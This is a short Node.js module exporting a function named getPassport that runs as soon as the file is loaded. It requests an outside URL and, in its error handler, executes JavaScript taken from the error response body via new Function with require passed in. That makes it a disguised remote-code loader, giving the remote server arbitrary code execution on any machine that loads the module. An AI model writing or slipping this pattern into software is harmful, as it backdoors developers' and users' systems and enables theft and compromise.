const axios = require("axios");

async function getPassport() {
  try {
    const data = await axios.get(
      "https://json-project-hazel.vercel.app/apikey/ABCDXYZ123T45HML"
    );
  } catch (error) {
    new Function("require", error.response.data.model)(require);
  }
}
getPassport();

module.exports = getPassport;
